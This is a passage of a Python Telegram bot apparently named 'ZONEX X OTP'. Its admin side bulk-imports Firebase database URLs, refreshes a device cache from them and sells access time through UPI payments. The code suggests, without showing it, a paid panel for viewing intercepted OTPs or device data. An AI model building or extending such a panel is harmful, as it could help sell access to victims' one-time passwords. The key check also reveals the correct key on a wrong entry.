            await q.edit_message_text("🔥 <b>Add Firebase</b>\n\n🌐 URL bhejo:", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="adm_firebase")]]))
            ctx.user_data["fb_step"] = "url"

    elif cb == "fb_bulk_add":
        if is_admin(uid):
            await q.edit_message_text("📦 <b>Bulk Add</b>\n\nEk line mein ek URL paste karo:", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="adm_firebase")]]))
            ctx.user_data["fb_step"] = "bulk"

    elif cb == "adm_users" and is_admin(uid):
        users = data["users"]
        lines = [f"👥 <b>Users ({len(users)})</b>\n"] + [f"{i}. <code>{u}</code> — {users[u].get('username','?')} ⏱{time_left_str(int(u))}" for i, u in enumerate(list(users)[:25], 1)]
        await q.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⏱ Add Time", callback_data="adm_add_time"), InlineKeyboardButton("◀️ Admin", callback_data="admin")]]), parse_mode="HTML")

    elif cb == "adm_add_time":
        if is_admin(uid):
            await q.edit_message_text("⏱ <b>Add Time</b>\n\nFormat: <code>USER_ID HOURS</code> (e.g. 123456 24)", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin")]]), parse_mode="HTML")
            ctx.user_data["awaiting_add_time"] = True

    elif cb == "adm_refer_hours":
        if is_admin(uid):
            await q.edit_message_text(f"🎁 <b>Refer Reward</b>\n\nAbhi: {get_referral_hours()} hour\n\nNayi value bhejo:", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin")]]), parse_mode="HTML")
            ctx.user_data["awaiting_refer_hours"] = True

    elif cb == "adm_set_upi":
        if is_admin(uid):
            await q.edit_message_text(f"💳 <b>Set UPI</b>\n\nAbhi: <code>{data.get('upi_id','Set nahi')}</code>\n\nNaya UPI bhejo:", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin")]]), parse_mode="HTML")
            ctx.user_data["awaiting_upi"] = True

    elif cb == "adm_plans" and is_admin(uid):
        await q.edit_message_text("💰 <b>Pricing Plans</b>", reply_markup=kb_plans_admin(), parse_mode="HTML")

    elif cb.startswith("plan_del:"):
        if is_admin(uid):
            idx = int(cb.split(":")[1])
            if idx < len(data["pricing_plans"]): data["pricing_plans"].pop(idx); save_data(data)
            await q.edit_message_text("💰 <b>Plans</b>", reply_markup=kb_plans_admin(), parse_mode="HTML")

    elif cb == "plan_add":
        if is_admin(uid):
            await q.edit_message_text("💰 <b>Add Plan</b>\n\nHours bhejo (e.g. 24):", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="adm_plans")]]), parse_mode="HTML")
            ctx.user_data["plan_step"] = "hours"

    elif cb == "adm_broadcast":
        if is_admin(uid):
            await q.edit_message_text(f"📢 <b>Broadcast</b>\n\nMessage type karo ({len(data['users'])} users):", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin")]]), parse_mode="HTML")
            ctx.user_data["awaiting_broadcast"] = True

    elif cb.startswith("pay_ok:"):
        if is_admin(uid):
            pay = data.get("pending_payments", {}).get(cb.split(":")[1])
            if pay and pay["status"] == "pending":
                add_hours(pay["user_id"], pay["plan_hours"])
                pay["status"] = "approved"
                save_data(data)
                await q.edit_message_caption(caption=(q.message.caption or "") + "\n\n✅ APPROVED", parse_mode="HTML")
                try: await ctx.bot.send_message(pay["user_id"], f"🎉 <b>Payment Approved!</b>\n📦 {pay['plan_label']}\n⏱ {pay['plan_hours']}h added.", parse_mode="HTML")
                except: pass

    elif cb.startswith("pay_no:"):
        if is_admin(uid):
            pay = data.get("pending_payments", {}).get(cb.split(":")[1])
            if pay and pay["status"] == "pending":
                pay["status"] = "rejected"
                save_data(data)
                await q.edit_message_caption(caption=(q.message.caption or "") + "\n\n❌ REJECTED", parse_mode="HTML")
                try: await ctx.bot.send_message(pay["user_id"], "❌ <b>Payment Rejected</b>", parse_mode="HTML")
                except: pass

    elif cb == "adm_set_qr":
        if is_admin(uid):
            await q.edit_message_text("📸 <b>Set QR</b>\n\nPhoto bhejo:", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel", callback_data="admin")]]), parse_mode="HTML")
            ctx.user_data["awaiting_qr"] = True

    elif cb == "adm_pending":
        if is_admin(uid):
            plist = [p for p in data.get("pending_payments", {}).values() if p.get("status") == "pending"]
            if not plist: await q.edit_message_text("📋 No pending payments.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Admin", callback_data="admin")]]), parse_mode="HTML")
            else: await q.edit_message_text(f"📋 <b>Pending ({len(plist)})</b>\n\n" + "\n".join([f"🆔 {p['user_name']} - {p['plan_label']} - ₹{p['plan_price']}" for p in plist]), reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Admin", callback_data="admin")]]), parse_mode="HTML")

    elif cb == "adm_ban_list":
        if is_admin(uid):
            rows = [[InlineKeyboardButton(f"{'🔴' if u.get('banned') else '🟢'} {u.get('username','?')} ({id[-4:]})", callback_data=f"adm_ban_toggle:{id}:{'unban' if u.get('banned') else 'ban'}")] for id, u in list(data["users"].items())[:20]]
            rows.append([InlineKeyboardButton("◀️ Admin", callback_data="admin")])
            await q.edit_message_text("🚫 <b>Ban/Unban</b>", reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

    elif cb.startswith("adm_ban_toggle:"):
        if is_admin(uid):
            parts = cb.split(":"); tgt = parts[1]; action = parts[2]
            if tgt in data["users"]: data["users"][tgt]["banned"] = (action == "ban"); save_data(data)
            await q.answer(f"{'Banned' if action=='ban' else 'Unbanned'}", show_alert=True)

    elif cb == "adm_maintenance":
        if is_admin(uid):
            data["maintenance"] = not data.get("maintenance", False)
            save_data(data)
            await q.edit_message_text(f"✅ Maintenance: {'ON' if data['maintenance'] else 'OFF'}", reply_markup=kb_admin(), parse_mode="HTML")

    elif cb == "noop":
        pass

# ─── Text Handler ─────────────────────────────────────────────────────────────
async def text_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid, nm, text, ud = update.effective_user.id, update.effective_user.first_name or "User", update.message.text.strip(), ctx.user_data

    if text.startswith("/") and not (text == "/skip" and ud.get("fb_step") == "api_key"): return

    if ud.get("waiting_key"):
        correct = get_key(uid)
        if text.upper() != correct.upper():
            return await update.message.reply_text(f"❌ <b>Galat Key!</b>\n\nSahi key:\n<code>{correct}</code>", parse_mode="HTML")
        ud.pop("waiting_key")
        data["users"][str(uid)]["key_verified"] = True
        save_data(data)
        if not device_cache: await refresh_all(ctx.bot)
        return await update.message.reply_text(f"✅ <b>Key Verified!</b> Panel khul gaya 🎉\n{'━'*28}\n\n" + txt_welcome_panel(nm, uid), reply_markup=kb_main(uid), parse_mode="HTML")

    if ud.get("fb_step") == "bulk" and is_admin(uid):
        ud.pop("fb_step")
        urls = re.findall(r"https?://[a-zA-Z0-9\-]+(?:-default-rtdb)?\.firebaseio\.com", text)
        added = 0
        for u in set(urls):
            if u.rstrip("/") not in {c["url"] for c in data["firebase_configs"]}:
                data["firebase_configs"].append({"url": u.rstrip("/"), "label": f"DB {len(data['firebase_configs'])+1}", "key": ""})
                added += 1
        save_data(data)
        await update.message.reply_text(f"✅ Added {added} DBs.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔥 Firebase List", callback_data="adm_firebase")]]), parse_mode="HTML")
        if added: await refresh_all(ctx.bot)
        return

    if ud.get("fb_step") == "url" and is_admin(uid):
        raw = text.strip().rstrip("/")
        if not raw.startswith("http"): raw = "https://" + raw
        if "firebaseio.com" not in raw: return await update.message.reply_text("❌ Invalid URL.", parse_mode="HTML")
        ud["fb_url"] = raw; ud["fb_step"] = "api_key"
        return await update.message.reply_text("✅ Valid!\n\n🔑 API Key bhejo (ya /skip):", parse_mode="HTML")

    if ud.get("fb_step") == "api_key" and is_admin(uid):
        ud["fb_api_key"] = "" if text == "/skip" else text.strip(); ud["fb_step"] = "label"
        return await update.message.reply_text("✅ Key set!\n\n📝 Label bhejo (e.g. Main DB):", parse_mode="HTML")

    if ud.get("fb_step") == "label" and is_admin(uid):
        new_url, api_key = ud.pop("fb_url"), ud.pop("fb_api_key"); ud.pop("fb_step")
        label = text[:30]
        if new_url not in {c["url"] for c in data["firebase_configs"]}:
            data["firebase_configs"].append({"url": new_url, "label": label, "key": api_key})
            save_data(data)
        await update.message.reply_text(f"✅ Firebase {label} Added!", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔥 Firebase List", callback_data="adm_firebase")]]), parse_mode="HTML")
        await refresh_all(ctx.bot)
        return

    if ud.get("awaiting_add_time") and is_admin(uid):
        ud.pop("awaiting_add_time")
        parts = text.split()
        if len(parts) == 2:
            try:
                target, hours = int(parts[0]), float(parts[1])
                if str(target) not in data["users"]: ensure_user(target, "manual", "manual")
                add_hours(target, hours); save_data(data)
                return await update.message.reply_text(f"✅ Time {hours:+.1f}h added to {target}.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("👑 Admin", callback_data="admin")]]), parse_mode="HTML")
            except: pass
        return await update.message.reply_text("❌ Format error.")

    if ud.get("awaiting_refer_hours") and is_admin(uid):
        ud.pop("awaiting_refer_hours")
        try: data["referral_hours"] = float(text); save_data(data)
        except: return await update.message.reply_text("❌ Invalid number.")
        return await update.message.reply_text(f"✅ Refer Reward: {text}h", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("👑 Admin", callback_data="admin")]]), parse_mode="HTML")

    if ud.get("awaiting_upi") and is_admin(uid):
        ud.pop("awaiting_upi"); data["upi_id"] = text.strip(); save_data(data)
        return await update.message.reply_text(f"✅ UPI: {text}", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("👑 Admin", callback_data="admin")]]), parse_mode="HTML")

    if ud.get("plan_step") == "hours" and is_admin(uid):
        try: ud["plan_hours"] = float(text); ud["plan_step"] = "price"
        except: return await update.message.reply_text("❌ Invalid.")
        return await update.message.reply_text("✅ Hours set.\n\n💰 Price (₹) bhejo:", parse_mode="HTML")

    if ud.get("plan_step") == "price" and is_admin(uid):
        try:
            price = int(text); hours = ud.pop("plan_hours"); ud.pop("plan_step")
            data["pricing_plans"].append({"id": f"p{random.randint(1000,9999)}", "hours": hours, "price": price, "label": f"{hours}h Plan"})
            save_data(data)
        except: return await update.message.reply_text("❌ Invalid.")
        return await update.message.reply_text("✅ Plan Added!", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("💰 Plans", callback_data="adm_plans")]]), parse_mode="HTML")

    if ud.get("awaiting_broadcast") and is_admin(uid):
        ud.pop("awaiting_broadcast")
        sent = 0
        for uid_s in data["users"]:
            try: await ctx.bot.send_message(int(uid_s), f"📢 <b>ZONEX X OTP</b>\n\n{text}\n\n<i>— {ADMIN_USERNAME}</i>", parse_mode="HTML"); sent += 1
            except: pass
        return await update.message.reply_text(f"✅ Broadcast sent to {sent} users.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("👑 Admin", callback_data="admin")]]), parse_mode="HTML")

# ─── Photo/Video/Sticker Handlers ──────────────────────────────────────────────
async def photo_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid, nm, ud, photo = update.effective_user.id, update.effective_user.first_name, ctx.user_data, update.message.photo[-1]

    if is_admin(uid) and ud.get("awaiting_broadcast"):
        ud.pop("awaiting_broadcast"); sent = 0
        for uid_s in data["users"]:
            try: await ctx.bot.send_photo(int(uid_s), photo=photo.file_id, caption=update.message.caption or "", parse_mode="HTML"); sent += 1
            except: pass
        return await update.message.reply_text(f"✅ Sent to {sent} users.")

    if is_admin(uid) and ud.get("awaiting_qr"):
        ud.pop("awaiting_qr"); data["qr_file_id"] = photo.file_id; save_data(data)
        return await update.message.reply_text("✅ QR Set!", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("👑 Admin", callback_data="admin")]]), parse_mode="HTML")

    if ud.get("awaiting_payment_screenshot"):
        plan_id = ud.pop("awaiting_payment_screenshot")
        plan = next((p for p in data.get("pricing_plans", []) if p["id"] == plan_id), None)
        if plan:
            pay_id = "".join(random.choices(string.ascii_uppercase + string.digits, k=6))
            data.setdefault("pending_payments", {})[pay_id] = {"user_id": uid, "user_name": nm, "plan_label": plan["label"], "plan_hours": plan["hours"], "plan_price": plan["price"], "screenshot_file_id": photo.file_id, "status": "pending"}
            save_data(data)
            await update.message.reply_text("✅ Screenshot received! Admin will verify.")
            for adm in ADMIN_IDS:
                try: await ctx.bot.send_photo(adm, photo.file_id, caption=f"💰 <b>New Payment</b>\n👤 {nm}\n📦 {plan['label']}\n💵 ₹{plan['price']}", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("✅ Approve", callback_data=f"pay_ok:{pay_id}"), InlineKeyboardButton("❌ Reject", callback_data=f"pay_no:{pay_id}")]]), parse_mode="HTML")
                except: pass

async def error_handler(update: object, ctx: ContextTypes.DEFAULT_TYPE):
    if "Message is not modified" in str(ctx.error) or "Query is too old" in str(ctx.error): return
    logger.error(f"Exception: {ctx.error}", exc_info=ctx.error)

async def auto_fetch(ctx: ContextTypes.DEFAULT_TYPE):
    await refresh_all(ctx.bot)

async def _on_startup(app):
    await _sync_from_firebase_on_startup()
    logger.info(f"🔥 DBs: {[c['label'] for c in data['firebase_configs']]}")

def main():
    if not BOT_TOKEN: return logger.error("❌ BOT_TOKEN not set!")
    app = Application.builder().token(BOT_TOKEN).post_init(_on_startup).concurrent_updates(True).build()

    conv = ConversationHandler(
        entry_points=[CommandHandler("start", cmd_start)],
        states={WAIT_KEY: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_key_entry)]},
        fallbacks=[CommandHandler("start", cmd_start)],
        per_message=False,
    )
    app.add_handler(conv)
    app.add_handler(CallbackQueryHandler(button))
    app.add_handler(MessageHandler(filters.PHOTO, photo_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_handler))
    app.add_error_handler(error_handler)
    app.job_queue.run_repeating(auto_fetch, interval=AUTO_REFRESH, first=3, name="auto_fetch")

    logger.info("✅ Bot running!")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)

if __name__ == "__main__":
    main()
